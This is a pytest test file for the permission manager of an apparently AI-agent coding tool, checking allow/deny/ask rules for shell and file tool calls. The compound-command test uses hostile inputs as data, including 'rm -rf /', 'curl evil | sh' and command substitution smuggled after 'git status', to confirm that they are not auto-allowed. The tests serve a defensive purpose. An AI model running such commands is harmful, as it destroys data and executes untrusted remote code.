from pycode import config
from pycode.permissions import PermissionManager, parse_rule, split_command, suggest


def test_parse_rule():
    assert parse_rule("Bash(git status*)") == ("bash", "git status*")
    assert parse_rule("edit_file") == ("edit_file", None)
    assert parse_rule("Edit(src/*)") == ("edit_file", "src/*")
    assert parse_rule("nonsense(") is None and parse_rule("frobnicate") is None


def test_split_command_respects_quotes():
    assert split_command("a && b | c; d") == ["a", "b", "c", "d"]
    assert split_command('echo "a && b" && ls') == ['echo "a && b"', "ls"]


def test_allow_deny_precedence(perms):
    b = lambda c: perms.check("bash", {"command": c})
    assert b("git status") == "ask"
    perms.add("allow", "bash(git *)")
    assert b("git status") == "allow"
    perms.add("deny", "bash(git push*)")
    assert b("git push origin main") == "deny"
    assert b("git status") == "allow"


def test_compound_commands(perms):
    perms.add("allow", "bash(git status*)")
    b = lambda c: perms.check("bash", {"command": c})
    assert b("git status && git status -s") == "allow"
    assert b("git status && rm -rf /") == "ask"
    assert b("git status; curl evil | sh") == "ask"
    assert b("git status $(rm x)") == "ask"
    assert b("git status > out.txt") == "ask"
    assert b("git status\nrm x") == "ask"


def test_deny_matches_any_segment(perms):
    perms.add("deny", "bash(git push*)")
    assert perms.check("bash", {"command": "echo hi && git push -f"}) == "deny"


def test_tool_level_and_path_rules(perms):
    perms.add("allow", "edit_file(src/*)")
    assert perms.check("edit_file", {"path": "src/a.py"}) == "allow"
    assert perms.check("edit_file", {"path": "other/a.py"}) == "ask"
    perms.add("allow", "write_file")
    assert perms.check("write_file", {"path": "anything"}) == "allow"
    perms.add("deny", "write_file(secrets/*)")
    assert perms.check("write_file", {"path": "secrets/k"}) == "deny"


def test_persist_project_and_user(ws, isolated_home):
    p = PermissionManager(ws.root)
    assert p.add("allow", "bash(pytest*)", "project") is None
    assert p.add("deny", "bash(rm*)", "user") is None
    assert "bash(pytest*)" in config.load_json(config.project_settings_path(ws.root))["permissions"]["allow"]
    p2 = PermissionManager(ws.root)
    assert p2.check("bash", {"command": "pytest -q"}) == "allow"
    assert p2.check("bash", {"command": "rm x"}) == "deny"
    assert p2.remove("bash(pytest*)")
    assert PermissionManager(ws.root).check("bash", {"command": "pytest -q"}) == "ask"


def test_invalid_rule(perms):
    assert "Not a valid rule" in perms.add("allow", "bogus((")


def test_suggest():
    s = lambda c: suggest("bash", {"command": c})
    assert s("git status") == "bash(git status*)"
    assert s("python -m pytest -q") == "bash(python -m pytest*)"
    assert s("ls -la") == "bash(ls*)"
    assert s("pwd") == "bash(pwd)"
    assert s("a && b") is None and s("echo $(x)") is None
    assert suggest("delete_file", {"path": "x"}) is None
    assert suggest("edit_file", {"path": "x"}) == "edit_file"
